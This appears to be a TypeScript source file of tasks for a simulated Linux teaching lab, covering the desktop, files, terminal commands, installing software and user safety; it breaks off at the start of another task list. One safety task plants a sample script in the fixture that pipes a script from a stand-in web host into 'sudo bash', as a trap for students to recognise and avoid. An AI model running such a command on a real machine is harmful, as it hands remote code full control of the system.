// Copied from web/src/complabs/linux/tasks.ts; keep the two in step. The
// only difference: the "how" lines say tap and press and hold where the
// website says click and right-click, and leave out keyboard shortcuts a
// phone has not got, since the phone's screens are worked by touch.
// The Linux lab's tasks, part by part: the moves one at a time with how
// each is done, whole jobs to practise, and the mastery check drawn
// afresh at each attempt. Every task is judged on the machine as it is
// left (machine.ts): where files are and whether they are the same files,
// what they say and who may read them, which windows are open where, what
// is installed and from where, the accounts, what was fallen for. Never
// on which keys were pressed, so a file moved in Files or with mv passes
// alike. The few questions with a typed answer ask for something read off
// the machine itself (its kernel, a file's size), which only looking finds.
// No React here.

import { aboutQuestions, draw, safetyQuestions, type PartId } from './about';
import { inTrash, lookup } from './fs';
import {
  ADA, appName, machineOf, winOf, type Account, type AppId, type Machine, type Question, type Start, type Threat,
} from './machine';
import { isInstalled, KERNEL_NEW, upgrades, type Pkgs } from './packages';
import type { Cond, LabTask } from '../task';

export type Task = LabTask<Machine> & { part: PartId };
type C = Cond<Machine>;

const H = '/home/ada';
const USB = '/media/ada/USB-DRIVE';
export const PASSWORD = ADA.password as string;
const shortPath = (p: string) => p.replace(/^\/home\/ada/, '~');

// --- Conditions -------------------------------------------------------------

export const dirAt = (p: string): C => ({ says: `There is a folder ${shortPath(p)}`, met: (m) => lookup(m.fs, p)?.kind === 'dir' });
export const fileAt = (p: string): C => ({ says: `There is a file ${shortPath(p)}`, met: (m) => lookup(m.fs, p)?.kind === 'file' });
export const gone = (p: string): C => ({ says: `${shortPath(p)} is gone from there`, met: (m) => lookup(m.fs, p) === undefined });
// The very file that was at `from` when the task began, now at `p`: a
// copy given the name does not pass for a move.
export function same(p: string, from: string, start: () => Machine): C {
  let id: number | undefined;
  return {
    says: `${shortPath(from)} is now ${shortPath(p)} (the same file, not a copy)`,
    met: (m) => { id ??= lookup(start().fs, from)?.id; return id !== undefined && lookup(m.fs, p)?.id === id; },
  };
}
// A copy: there, with the same words, and the original still in its place.
export function copied(p: string, from: string, start: () => Machine): C {
  let orig: { id: number; text?: string; size?: number } | undefined;
  return {
    says: `${shortPath(p)} is a copy of ${shortPath(from)}, which is still there`,
    met: (m) => {
      orig ??= lookup(start().fs, from);
      const a = lookup(m.fs, p);
      const b = lookup(m.fs, from);
      return !!orig && !!a && !!b && b.id === orig.id && a.id !== orig.id && a.text === orig.text && a.size === orig.size;
    },
  };
}
// The words of a file, line by line; a missing last newline does not count against it.
export const says = (p: string, lines: readonly string[]): C => ({
  says: `${shortPath(p)} says exactly: ${lines.join(' / ')}`,
  met: (m) => { const t = lookup(m.fs, p)?.text; return t !== undefined && t.replace(/\n$/, '') === lines.join('\n'); },
});
export const binned = (name: string): C => ({ says: `${name} is in the Trash`, met: (m) => inTrash(m.fs, H).some((n) => n.name === name) });
export const trashEmpty: C = { says: 'The Trash is empty', met: (m) => inTrash(m.fs, H).length === 0 };
export const privateTo = (p: string): C => ({
  says: `Only you may read or change ${shortPath(p)}`,
  met: (m) => { const n = lookup(m.fs, p); return !!n && n.owner === 'ada' && (n.mode & 0o600) === 0o600 && (n.mode & 0o077) === 0; },
});
export const cwdIs = (p: string): C => ({ says: `The terminal is in ${shortPath(p)}`, met: (m) => m.sh.cwd === p });
export const filesShows = (p: string): C => ({ says: `Files shows ${shortPath(p)}`, met: (m) => !!winOf(m.desk, 'files') && m.files.at === p });
export const hiddenShown: C = { says: 'Files shows hidden files', met: (m) => !!winOf(m.desk, 'files') && m.files.hidden };

export const open = (a: AppId): C => ({ says: `${appName(a)} is open`, met: (m) => !!winOf(m.desk, a) });
export const closed = (a: AppId): C => ({ says: `${appName(a)} is closed`, met: (m) => !winOf(m.desk, a) });
export const inFront = (a: AppId): C => ({
  says: `${appName(a)} is in front, with the overview closed`,
  met: (m) => { const w = winOf(m.desk, a); return !!w && m.desk.focus === w.id && m.desk.view === 'desktop' && !w.min && m.desk.ws === w.ws; },
});
export const onWs = (a: AppId, ws: number): C => ({ says: `${appName(a)} is on workspace ${ws + 1}`, met: (m) => winOf(m.desk, a)?.ws === ws });
export const maxed = (a: AppId): C => ({ says: `${appName(a)} is maximised`, met: (m) => !!winOf(m.desk, a)?.max });
export const pinned = (a: AppId): C => ({ says: `${appName(a)} is pinned to the dock`, met: (m) => m.desk.dock.includes(a) });
export const unpinned = (a: AppId): C => ({ says: `${appName(a)} is not in the dock`, met: (m) => !m.desk.dock.includes(a) });
export const setting = <K extends keyof Machine['settings']>(k: K, v: Machine['settings'][K], said: string): C => ({ says: said, met: (m) => m.settings[k] === v });

export const hasPkg = (id: string, label: string, source?: Pkgs['installed'][string]['source']): C => ({
  says: `${label} is installed${source === 'deb' ? ' from Ubuntu\'s repositories' : source === 'flatpak' ? ' from Flathub' : ''}`, met: (m) => isInstalled(m.pkgs, id, source),
});
export const hasApp = (ids: readonly string[], label: string): C => ({ says: `${label} is installed`, met: (m) => ids.some((id) => isInstalled(m.pkgs, id)) });
export const noPkg = (id: string, label: string): C => ({ says: `${label} is not installed`, met: (m) => !isInstalled(m.pkgs, id) });
export const listsFresh: C = { says: 'The package lists are up to date', met: (m) => m.pkgs.listsFresh };
export const upToDate: C = { says: 'Every update is installed', met: (m) => upgrades(m.pkgs).length === 0 };
export const newKernel: C = { says: `The computer runs the new kernel (${KERNEL_NEW})`, met: (m) => m.pkgs.running === KERNEL_NEW };
export const safe = (t: Threat, said: string): C => ({ says: said, met: (m) => !m.fallen.includes(t) });
export const nothingFallen: C = { says: 'Nothing from outside the repositories was run or installed', met: (m) => m.fallen.length === 0 };

export const account = (u: string, kind: 'standard' | 'administrator'): C => ({
  says: `${u} has a ${kind} account with a password`,
  met: (m) => { const a = m.users.find((x) => x.username === u); return !!a && a.admin === (kind === 'administrator') && !!a.password; },
});
export const passwordIs = (p: string): C => ({ says: `Your password is now ${p}`, met: (m) => m.users.find((u) => u.username === 'ada')?.password === p });
export const lockedNow: C = { says: 'The screen is locked', met: (m) => m.locked };

// A typed answer; `tests` accepts the ways it is rightly written.
export const answer = (said: string, ...tests: readonly (string | RegExp)[]): C => ({
  says: `You typed ${said}`,
  met: (m) => m.answer !== null && tests.some((t) => (typeof t === 'string' ? m.answer?.trim() === t : t.test(m.answer?.trim() ?? ''))),
});
// The answer is whatever the machine's own kernel is, so it has to be looked up.
export const kernelAnswer: C = { says: 'You typed the kernel release this computer runs', met: (m) => m.answer?.trim() === m.pkgs.running };
export const rightAnswer = (qn: Question, i: number): C => ({ says: `Question ${i + 1} is answered right`, met: (m) => m.quiz?.chosen[qn.id] === qn.right });

// --- Starts -----------------------------------------------------------------

const start = (s: Start) => () => machineOf(s);
const quizTask = (id: string, title: string, ask: string, questions: readonly Question[], part: PartId): Task => ({
  id, part, title, ask, start: start({ quiz: questions }), conditions: questions.map(rightAnswer), how: [],
});

const school: Start['home'] = {
  Documents: {
    'timetable.pdf': 182000, 'marks.txt': 'Maths 71\nPhysics 64\nChemistry 58\n', 'maths-notes.txt': 'Indices and logarithms\n', 'physics-notes.txt': 'Motion in a straight line\n',
    'waec-syllabus.pdf': 880000, 'draft.txt': 'An early draft.\n',
  },
  Downloads: { 'IMG_2041.jpg': 2150000, 'IMG_2042.jpg': 1980000, 'song.mp3': 4200000, 'setup.tmp': '', 'cache.tmp': '' },
};

// --- The desktop ------------------------------------------------------------

const desktop: Task[] = [
  {
    id: 'd-activities', part: 'desktop', title: 'Activities and search', start: start({}),
    ask: 'Open the Activities overview, search for Terminal, and open it.',
    conditions: [inFront('terminal')],
    how: ['Tap Activities at the top left.', 'Type term: the search finds Terminal as you type.', 'Tap Terminal. The overview closes and the window opens in front.'],
  },
  {
    id: 'd-grid', part: 'desktop', title: 'The app grid', start: start({}),
    ask: 'Open Text Editor from the app grid.',
    conditions: [inFront('editor')],
    how: ['Tap Show Apps, the grid of dots at the end of the dock.', 'Tap Text Editor.'],
  },
  {
    id: 'd-pin', part: 'desktop', title: 'Pin to the dock', start: start({ open: ['terminal'] }),
    ask: 'Pin Terminal to the dock, so it is there after it is closed.',
    conditions: [pinned('terminal')],
    how: ['A running app that is not pinned shows at the end of the dock. Press and hold its icon.', 'Choose Pin to Dash.'],
  },
  {
    id: 'd-windows', part: 'desktop', title: 'Windows', start: start({ open: ['editor', 'files'] }),
    ask: 'Maximise Files, then close Text Editor.',
    conditions: [maxed('files'), closed('editor')],
    how: ['Each window has three buttons at the right of its title bar: minimise, maximise and close.', 'Tap maximise on Files. Tap Text Editor in the dock to bring it in front, then its close button.'],
  },
  {
    id: 'd-workspace', part: 'desktop', title: 'Workspaces', start: start({ open: ['editor', 'files'] }),
    ask: 'Put Text Editor on workspace 2. Files stays on workspace 1.',
    conditions: [onWs('editor', 1), onWs('files', 0)],
    how: ['Bring Text Editor in front.', 'Open its window menu (the ⋮ button at the left of the title bar) and choose Move to Workspace Right.', 'The view goes with it. Activities shows both workspaces; tap one to go to it.'],
  },
  {
    id: 'd-settings', part: 'desktop', title: 'Settings', start: start({}),
    ask: 'In Settings, make the style Dark and the clock 24-hour.',
    conditions: [setting('style', 'dark', 'The style is Dark'), setting('clock24', true, 'The clock shows 24-hour time')],
    how: ['Open Settings (from the dock or the app grid).', 'Appearance: choose Dark under Style.', 'System, then Date & Time: set Time Format to 24-hour. The clock on the top bar changes.'],
  },
];

const desktopPractice: Task[] = [
  {
    id: 'dp-revision', part: 'desktop', title: 'A desk for revision', start: start({}),
    ask: 'Open Files on workspace 1. Put Text Editor on workspace 2, in front. Pin Terminal to the dock. Make the style Dark.',
    conditions: [onWs('files', 0), onWs('editor', 1), inFront('editor'), pinned('terminal'), setting('style', 'dark', 'The style is Dark')],
    how: ['Open Terminal and pin it; it can be closed after.', 'Open Files. Open Text Editor and move it to the workspace on the right.', 'Settings, Appearance, Dark.'],
  },
  {
    id: 'dp-dock', part: 'desktop', title: 'Set the dock', start: start({ open: ['files'] }),
    ask: 'Take Software off the dock. Put the dock at the bottom of the screen and let it hide itself. Leave Settings open, maximised.',
    conditions: [unpinned('software'), setting('dockPosition', 'bottom', 'The dock is at the bottom'), setting('dockAutohide', true, 'The dock hides itself'), maxed('settings')],
    how: ['Press and hold Software in the dock and choose Unpin.', 'Settings, Appearance: Dock, Position on Screen: Bottom; Auto-hide the Dock on.', 'Maximise the Settings window.'],
  },
];

// --- Files ------------------------------------------------------------------

const withFiles = (extra: Partial<Start> = {}) => start({ home: school, usb: {}, open: ['files'], ...extra });
const letterInTrash = (): Machine => {
  const m = machineOf({ home: { ...school, Documents: { ...(school?.Documents as object), 'admission-letter.pdf': 210000 } }, usb: {}, open: ['files'] });
  const n = lookup(m.fs, `${H}/Documents/admission-letter.pdf`);
  const bin = lookup(m.fs, `${H}/.local/share/Trash/files`);
  if (!n || !bin) throw new Error('the letter was not made');
  return { ...m, fs: { ...m.fs, items: { ...m.fs.items, [n.id]: { ...n, parent: bin.id } }, trashed: { [n.id]: `${H}/Documents/admission-letter.pdf` } } };
};

const filesGuided: Task[] = [
  {
    id: 'f-open', part: 'files', title: 'Open a folder', start: withFiles(),
    ask: 'In Files, open Documents.', conditions: [filesShows(`${H}/Documents`)],
    how: ['Files opens in your home folder, /home/ada. Tap Documents twice (or tap it in the row of places). The path at the top shows where you are.'],
  },
  {
    id: 'f-new', part: 'files', title: 'New folder', start: withFiles(),
    ask: 'In Documents, make a folder called SS2.', conditions: [dirAt(`${H}/Documents/SS2`)],
    how: ['Open Documents.', 'Press New Folder, type SS2 and press Create.'],
  },
  {
    id: 'f-rename', part: 'files', title: 'Rename', start: withFiles(),
    ask: 'In Downloads, rename IMG_2041.jpg to science-fair.jpg.',
    conditions: [same(`${H}/Downloads/science-fair.jpg`, `${H}/Downloads/IMG_2041.jpg`, withFiles())],
    how: ['Open Downloads and tap IMG_2041.jpg once to select it.', 'Press Rename, type science-fair.jpg and press Rename. Names are case-sensitive: Science-Fair.jpg would be a different name.'],
  },
  {
    id: 'f-move', part: 'files', title: 'Move', start: withFiles(),
    ask: 'Move song.mp3 from Downloads to Music.',
    conditions: [same(`${H}/Music/song.mp3`, `${H}/Downloads/song.mp3`, withFiles())],
    how: ['Select song.mp3 in Downloads and press Cut.', 'Open Music and press Paste.'],
  },
  {
    id: 'f-usb', part: 'files', title: 'Copy to a USB drive', start: withFiles(),
    ask: 'Copy timetable.pdf from Documents to the USB drive. It must stay in Documents too.',
    conditions: [copied(`${USB}/timetable.pdf`, `${H}/Documents/timetable.pdf`, withFiles())],
    how: ['Select timetable.pdf and press Copy.', 'Tap USB-DRIVE in the row of places and press Paste. On Linux the drive is a folder in the one tree: /media/ada/USB-DRIVE.'],
  },
  {
    id: 'f-trash', part: 'files', title: 'Move to the Trash', start: withFiles(),
    ask: 'Delete draft.txt from Documents so that it can still be got back.',
    conditions: [gone(`${H}/Documents/draft.txt`), binned('draft.txt')],
    how: ['Select draft.txt and press Move to Trash. It goes to the Trash, from which it can be restored.', 'rm in the terminal would not do: it deletes for good.'],
  },
  {
    id: 'f-restore', part: 'files', title: 'Restore', start: letterInTrash,
    ask: 'admission-letter.pdf was deleted by mistake. Get it back.',
    conditions: [fileAt(`${H}/Documents/admission-letter.pdf`)],
    how: ['Tap Trash in the row of places.', 'Select admission-letter.pdf and press Restore. It goes back to the folder it came from.'],
  },
  {
    id: 'f-hidden', part: 'files', title: 'Hidden files', start: withFiles(),
    ask: 'Show the hidden files in your home folder.',
    conditions: [filesShows(H), hiddenShown],
    how: ['In your home folder, switch on Show Hidden Files (Ctrl+H on a keyboard).', 'The names starting with a dot appear: .bashrc, .profile, and .local, where the Trash is kept.'],
  },
  {
    id: 'f-perm', part: 'files', title: 'Permissions', start: withFiles(),
    ask: 'Make marks.txt private: nobody but you may read it.',
    conditions: [privateTo(`${H}/Documents/marks.txt`)],
    how: ['Select marks.txt and press Properties.', 'Open Permissions. You are its owner, with Read and Write. Set Group and Others to None.', 'In the terminal, ls -l shows it now as -rw-------; chmod 600 marks.txt does the same.'],
  },
];

const filesPractice: Task[] = [
  {
    id: 'fp-organise', part: 'files', title: 'Organise notes', start: withFiles({ answer: true }),
    ask: 'In Documents, make a folder Term1 with folders Maths and Physics in it. Move maths-notes.txt into Maths and physics-notes.txt into Physics. Then type the full path of physics-notes.txt.',
    conditions: [
      same(`${H}/Documents/Term1/Maths/maths-notes.txt`, `${H}/Documents/maths-notes.txt`, withFiles()),
      same(`${H}/Documents/Term1/Physics/physics-notes.txt`, `${H}/Documents/physics-notes.txt`, withFiles()),
      answer('its full path, from /', `${H}/Documents/Term1/Physics/physics-notes.txt`),
    ],
    how: ['Make Term1, open it, make Maths and Physics.', 'Cut each file from Documents and paste it in its folder.', 'A full path starts at / and names every folder: /home/ada/Documents/…'],
  },
  {
    id: 'fp-backup', part: 'files', title: 'Back up', start: withFiles(),
    ask: 'Make a folder Backup on the USB drive and copy both PDF files from Documents into it. Keep the originals.',
    conditions: [copied(`${USB}/Backup/timetable.pdf`, `${H}/Documents/timetable.pdf`, withFiles()), copied(`${USB}/Backup/waec-syllabus.pdf`, `${H}/Documents/waec-syllabus.pdf`, withFiles())],
    how: ['Open USB-DRIVE and make the folder.', 'In Documents press Select Several, tap both PDFs and Copy; open Backup and Paste.'],
  },
  {
    id: 'fp-clean', part: 'files', title: 'Clean up, carefully', start: letterInTrash,
    ask: 'Get admission-letter.pdf back from the Trash. Then delete both .tmp files in Downloads and empty the Trash.',
    conditions: [fileAt(`${H}/Documents/admission-letter.pdf`), gone(`${H}/Downloads/setup.tmp`), gone(`${H}/Downloads/cache.tmp`), trashEmpty],
    how: ['Restore the letter first: emptying the Trash before would destroy it.', 'Move the two .tmp files to the Trash, then open the Trash and press Empty.'],
  },
];

// --- The terminal ---------------------------------------------------------------

const termHome: Start['home'] = {
  ...school,
  Documents: { ...(school?.Documents as object), Projects: { 'plan.txt': 'Step 1\n' }, 'report.txt': 'SS2 report\n' },
  'notes.txt': 'Linux is a kernel.\n',
  'todo.txt': 'Revise logic gates\nRevise number bases\nRevise networks\n',
  'old-project': { 'index.html': '<p>old</p>\n', css: { 'style.css': 'p {}\n' } },
  project: { 'index.html': '<p>new</p>\n' },
};
const withTerm = (extra: Partial<Start> = {}) => start({ home: termHome, usb: {}, open: ['terminal'], ...extra });

const terminalGuided: Task[] = [
  {
    id: 't-pwd', part: 'terminal', title: 'Where am I?', start: withTerm({ answer: true }),
    ask: 'Find out which folder the terminal is in, and type its full path.',
    conditions: [answer('the folder\'s full path', H)],
    how: ['Type pwd (print working directory) and press Enter.', 'A terminal starts in your home folder. The prompt shows it as ~.'],
  },
  {
    id: 't-cd', part: 'terminal', title: 'Change folder', start: withTerm(),
    ask: 'Go into the folder Projects, which is in Documents.',
    conditions: [cwdIs(`${H}/Documents/Projects`)],
    how: ['Type cd Documents/Projects and press Enter. (Or cd Documents, then cd Projects.)', 'ls lists what is there. cd .. goes up one; cd alone goes home.', 'Tab finishes a name: type cd Doc and press Tab.'],
  },
  {
    id: 't-ls', part: 'terminal', title: 'List, long', start: withTerm({ answer: true }),
    ask: 'How big is IMG_2042.jpg, in Downloads? Type its size in bytes.',
    conditions: [answer('its size in bytes', '1980000')],
    how: ['ls Downloads lists the names. ls -l Downloads lists them long: permissions, owner, size in bytes, date and name.', 'ls -lh shows the size as 1.9M. ls -a shows hidden files too.'],
  },
  {
    id: 't-mkdir', part: 'terminal', title: 'Make folders', start: withTerm(),
    ask: 'Make a folder website in your home folder, with a folder css inside it.',
    conditions: [dirAt(`${H}/website`), dirAt(`${H}/website/css`)],
    how: ['mkdir website, then mkdir website/css.', 'mkdir -p website/css makes both at once.'],
  },
  {
    id: 't-echo', part: 'terminal', title: 'Write into a file', start: withTerm(),
    ask: 'Make the file school.txt in your home folder with this one line in it: Unity College, Ibadan',
    conditions: [says(`${H}/school.txt`, ['Unity College, Ibadan'])],
    how: ['echo "Unity College, Ibadan" > school.txt', 'The > sends what echo prints into the file instead of onto the screen. cat school.txt shows it.', 'touch school.txt would make it empty.'],
  },
  {
    id: 't-append', part: 'terminal', title: 'Add a line', start: withTerm(),
    ask: 'Add a second line to notes.txt, without losing the first: Ubuntu is a distribution.',
    conditions: [says(`${H}/notes.txt`, ['Linux is a kernel.', 'Ubuntu is a distribution.'])],
    how: ['echo "Ubuntu is a distribution." >> notes.txt', '>> adds to the end. A single > would replace the first line.', 'cat notes.txt to check.'],
  },
  {
    id: 't-cp', part: 'terminal', title: 'Copy', start: withTerm(),
    ask: 'In Documents, copy report.txt to report-backup.txt.',
    conditions: [copied(`${H}/Documents/report-backup.txt`, `${H}/Documents/report.txt`, withTerm())],
    how: ['cp Documents/report.txt Documents/report-backup.txt', 'cp takes what to copy, then where the copy goes.'],
  },
  {
    id: 't-mv', part: 'terminal', title: 'Move many', start: withTerm(),
    ask: 'Move both .jpg photos from Downloads to Pictures.',
    conditions: [same(`${H}/Pictures/IMG_2041.jpg`, `${H}/Downloads/IMG_2041.jpg`, withTerm()), same(`${H}/Pictures/IMG_2042.jpg`, `${H}/Downloads/IMG_2042.jpg`, withTerm())],
    how: ['mv Downloads/*.jpg Pictures', '* stands for any characters: *.jpg is every name ending in .jpg. ls Downloads/*.jpg first shows what it will catch.', 'mv old new also renames.'],
  },
  {
    id: 't-rm', part: 'terminal', title: 'Delete, with care', start: withTerm(),
    ask: 'Delete the folder old-project and everything in it. Keep project.',
    conditions: [gone(`${H}/old-project`), dirAt(`${H}/project`), fileAt(`${H}/project/index.html`)],
    how: ['ls old-project first: check what will go.', 'rm -r old-project. There is no Trash: it is gone for good.', 'Tab helps here too: a typo in a name to rm can delete the wrong thing.'],
  },
  {
    id: 't-nano', part: 'terminal', title: 'Edit with nano', start: withTerm(),
    ask: 'Open todo.txt in nano and change its second line to: Revise the kernel',
    conditions: [says(`${H}/todo.txt`, ['Revise logic gates', 'Revise the kernel', 'Revise networks'])],
    how: ['nano todo.txt opens it in the terminal.', 'Change the line. Write Out (Ctrl+O on a keyboard) saves, Exit (Ctrl+X) leaves; the keys are listed at the bottom, ^ meaning Ctrl.'],
  },
  {
    id: 't-help', part: 'terminal', title: 'Finding help', start: withTerm({ answer: true }),
    ask: 'Which option makes ls -l show sizes as 4.0K and 2.1M instead of bytes? Look it up, then type the option.',
    conditions: [answer('the option', '-h', '--human-readable')],
    how: ['man ls shows the manual page (q to leave). ls --help prints a summary.', 'Look for "human-readable".'],
  },
  {
    id: 't-sudo', part: 'terminal', title: 'sudo', start: withTerm(),
    ask: 'Make the folder /opt/school. It is outside your home folder, so only root may.',
    given: [`Your password: ${PASSWORD}`],
    conditions: [dirAt('/opt/school')],
    how: ['mkdir /opt/school says Permission denied: /opt belongs to root.', 'sudo mkdir /opt/school. sudo asks for your own password; nothing shows as you type it. Press Enter.', 'For the next few minutes sudo does not ask again.'],
  },
];

const terminalPractice: Task[] = [
  {
    id: 'tp-tidy', part: 'terminal', title: 'Tidy Downloads', start: withTerm(),
    ask: 'Make the folder Photos inside Pictures and move both .jpg files from Downloads into it. Delete both .tmp files from Downloads.',
    conditions: [same(`${H}/Pictures/Photos/IMG_2041.jpg`, `${H}/Downloads/IMG_2041.jpg`, withTerm()), same(`${H}/Pictures/Photos/IMG_2042.jpg`, `${H}/Downloads/IMG_2042.jpg`, withTerm()), gone(`${H}/Downloads/setup.tmp`), gone(`${H}/Downloads/cache.tmp`), fileAt(`${H}/Downloads/song.mp3`)],
    how: ['mkdir Pictures/Photos', 'mv Downloads/*.jpg Pictures/Photos', 'rm Downloads/*.tmp'],
  },
  {
    id: 'tp-private', part: 'terminal', title: 'A private file', start: withTerm(),
    ask: 'Make ~/Documents/os.txt with exactly three lines: Kernel, Shell, Desktop. Then make it readable by you alone.',
    conditions: [says(`${H}/Documents/os.txt`, ['Kernel', 'Shell', 'Desktop']), privateTo(`${H}/Documents/os.txt`)],
    how: ['echo Kernel > Documents/os.txt, then >> for the other two (or write them in nano).', 'chmod 600 Documents/os.txt: 6 (read and write) for you, 0 for the group and others.'],
  },
  {
    id: 'tp-backup', part: 'terminal', title: 'Back up a folder', start: withTerm(),
    ask: 'Copy the folder project, with everything in it, to the USB drive (/media/ada/USB-DRIVE) as project-backup.',
    conditions: [dirAt(`${USB}/project-backup`), copied(`${USB}/project-backup/index.html`, `${H}/project/index.html`, withTerm())],
    how: ['cp -r project /media/ada/USB-DRIVE/project-backup', 'Without -r, cp refuses a folder.'],
  },
];

// --- Installing software ----------------------------------------------------------

const withCowsay = (p: Pkgs): Pkgs => ({ ...p, installed: { ...p.installed, cowsay: { source: 'deb', version: '3.03+dfsg2-8' } } });
const softGuided: Task[] = [
  {
    id: 's-store', part: 'software', title: 'The app store', start: start({ open: ['software'] }),
    ask: 'In Software, find VLC and install it.',
    given: [`Your password: ${PASSWORD}`],
    conditions: [hasApp(['vlc', 'org.videolan.VLC'], 'VLC')],
    how: ['Type vlc in Software\'s search box.', 'Open VLC. Source shows where it comes from: Ubuntu\'s repositories or Flathub. Press Install and give your password when asked.', 'It appears in the app grid.'],
  },
  {
    id: 's-apt', part: 'software', title: 'apt', start: start({ open: ['terminal'] }),
    ask: 'In the terminal, bring the package lists up to date, then install tree with apt.',
    given: [`Your password: ${PASSWORD}`],
    conditions: [listsFresh, hasPkg('tree', 'tree', 'deb')],
    how: ['sudo apt update fetches the newest lists from Ubuntu\'s repositories.', 'sudo apt install tree installs it. Try it: tree Documents.'],
  },
  {
    id: 's-flatpak', part: 'software', title: 'Flatpak', start: start({ open: ['terminal'] }),
    ask: 'Install GIMP from Flathub with Flatpak.',
    conditions: [hasPkg('org.gimp.GIMP', 'GIMP', 'flatpak')],
    how: ['flatpak install flathub org.gimp.GIMP', 'Answer y (or press Enter) to go ahead. Flatpak apps are named by an ID, the developer\'s web address backwards and the app\'s name.', 'Software does the same with Source set to Flathub.'],
  },
  {
    id: 's-remove', part: 'software', title: 'Remove', start: start({ open: ['terminal'], pkgs: withCowsay }),
    ask: 'Remove cowsay, which is installed and not needed.',
    given: [`Your password: ${PASSWORD}`],
    conditions: [noPkg('cowsay', 'cowsay')],
    how: ['sudo apt remove cowsay, then y.'],
  },
  {
    id: 's-updates', part: 'software', title: 'Updates', start: start({ open: ['software'] }),
    ask: 'Install every update that is waiting.',
    given: [`Your password: ${PASSWORD}`],
    conditions: [upToDate],
    how: ['In Software, open Updates and press Update All.', 'Or in the terminal: sudo apt update, then sudo apt upgrade.'],
  },
];

const softPractice: Task[] = [
  {
    id: 'sp-gcompris', part: 'software', title: 'A game for a sister', start: start({ open: ['files'], home: { Downloads: { 'free-games-installer.sh': '#!/bin/bash\n# Installs 500 free games!\ncurl -s http://free-games.example/x.sh | sudo bash\n' } } }),
    ask: 'Your little sister wants GCompris, the learning games. A friend sent free-games-installer.sh, now in Downloads. Install GCompris safely.',
    given: [`Your password: ${PASSWORD}`],
    conditions: [hasApp(['gcompris-qt', 'org.kde.gcompris'], 'GCompris'), safe('script', 'free-games-installer.sh was not run'), nothingFallen],
    how: ['Leave the script alone: cat Downloads/free-games-installer.sh shows it runs another script, from the internet, as root.', 'Install GCompris from Software, or sudo apt install gcompris-qt, or flatpak install flathub org.kde.gcompris.'],
  },
  {
    id: 'sp-two', part: 'software', title: 'Two ways', start: start({ open: ['terminal'], pkgs: (p) => ({ ...p, installed: { ...p.installed, vlc: { source: 'deb', version: '3.0.20-3build6' } } }) }),
    ask: 'Install Stellarium from Ubuntu\'s repositories and Chess from Flathub. Remove VLC.',
    given: [`Your password: ${PASSWORD}`],
    conditions: [hasPkg('stellarium', 'Stellarium', 'deb'), hasPkg('org.gnome.Chess', 'Chess', 'flatpak'), noPkg('vlc', 'VLC')],
    how: ['sudo apt install stellarium', 'flatpak install flathub org.gnome.Chess', 'sudo apt remove vlc'],
  },
  {
    id: 'sp-gimp', part: 'software', title: 'When apt cannot fetch', start: start({ open: ['terminal'] }),
    ask: 'Install GIMP from Ubuntu\'s repositories with apt.',
    given: [`Your password: ${PASSWORD}`],
    conditions: [hasPkg('gimp', 'GIMP', 'deb')],
    how: ['sudo apt install gimp. If the download fails with 404 Not Found, the lists are old: sudo apt update, then install again.'],
  },
];

// --- Users and safety -------------------------------------------------------------

const femi: Account = { username: 'femi', name: 'Femi Obi', admin: true, password: 'Femi-2010-x' };
const usersGuided: Task[] = [
  {
    id: 'u-add', part: 'users', title: 'Add an account', start: start({ open: ['settings'] }),
    ask: 'Tunde Bello will use this computer too. Give him a standard account, username tunde, with a password of his own.',
    given: [`Your password: ${PASSWORD}`, 'A password for Tunde: Ogun-River-19'],
    conditions: [account('tunde', 'standard')],
    how: ['Settings, System, Users. Press Unlock… and give your password: changing accounts needs an administrator. Then press Add User…', 'Account Type Standard, his name, the username, and his password twice. Press Add.', 'He now has /home/tunde, which you cannot open: ls /home/tunde says Permission denied.'],
  },
  {
    id: 'u-standard', part: 'users', title: 'Fewer rights', start: start({ open: ['settings'], users: [ADA, femi] }),
    ask: 'Femi has an administrator account he does not need. Make it a standard account.',
    given: [`Your password: ${PASSWORD}`],
    conditions: [account('femi', 'standard')],
    how: ['Settings, System, Users. Press Unlock… and give your password, then open Femi Obi and turn Administrator off.', 'groups femi in the terminal shows sudo is gone.'],
  },
  {
    id: 'u-lock', part: 'users', title: 'Screen lock', start: start({ open: ['settings'], settings: { blankMinutes: 15, autoLock: false } }),
    ask: 'Make the screen blank after 5 minutes and lock itself as soon as it does.',
    conditions: [setting('blankMinutes', 5, 'The screen blanks after 5 minutes'), setting('autoLock', true, 'Automatic Screen Lock is on'), setting('lockDelayMinutes', 0, 'It locks as soon as the screen turns off')],
    how: ['Settings, Privacy & Security, Screen Lock.', 'Blank Screen Delay: 5 minutes. Automatic Screen Lock on; Automatic Screen Lock Delay: Screen Turns Off.'],
  },
  {
    id: 'u-locknow', part: 'users', title: 'Lock now', start: start({ open: ['files'] }),
    ask: 'You are leaving the room for a minute. Lock the screen.',
    conditions: [lockedNow],
    how: ['The system menu at the top right, then Lock (Super+L on a keyboard).', 'Everything stays open behind the lock; your password opens it again.'],
  },
  {
    id: 'u-kernel', part: 'users', title: 'Updates and restart', start: start({ open: ['terminal'] }),
    ask: 'Install every update, including the new kernel, and make the computer run the new kernel.',
    given: [`Your password: ${PASSWORD}`],
    conditions: [upToDate, newKernel],
    how: ['sudo apt update, then sudo apt upgrade (or Software, Updates).', 'uname -r still shows the old kernel: the running one is only replaced at a restart. Restart from the system menu (or sudo reboot); then uname -r shows the new one.'],
  },
  quizTask('u-judge', 'What would you do?', 'Answer each.', draw(safetyQuestions, 4, 1), 'users'),
];

const usersPractice: Task[] = [
  {
    id: 'up-chidi', part: 'users', title: 'Set up for a visitor', start: start({ open: ['settings'], settings: { blankMinutes: 0, autoLock: false } }),
    ask: 'Chidi Okeke, your cousin, will use the computer for a week. Give him a standard account, username chidi. Make the screen blank after 3 minutes and lock itself.',
    given: [`Your password: ${PASSWORD}`, 'A password for Chidi: Udi-Hills-22'],
    conditions: [account('chidi', 'standard'), setting('blankMinutes', 3, 'The screen blanks after 3 minutes'), setting('autoLock', true, 'Automatic Screen Lock is on')],
    how: ['Settings, System, Users: Unlock…, then Add User…', 'Settings, Privacy & Security, Screen Lock.'],
  },
  {
    id: 'up-passwd', part: 'users', title: 'A new password', start: start({ open: ['terminal'] }),
    ask: 'Your password has been seen. Change it to Mango-Tree-27 with passwd.',
    given: [`Your password now: ${PASSWORD}`],
    conditions: [passwordIs('Mango-Tree-27')],
    how: ['passwd asks for the current password, then the new one twice. Nothing shows as you type.'],
  },
  quizTask('up-judge', 'What would you do?', 'Answer each.', draw(safetyQuestions, 5, 2), 'users'),
];

// --- What Linux is ----------------------------------------------------------------

const aboutGuided: Task[] = [
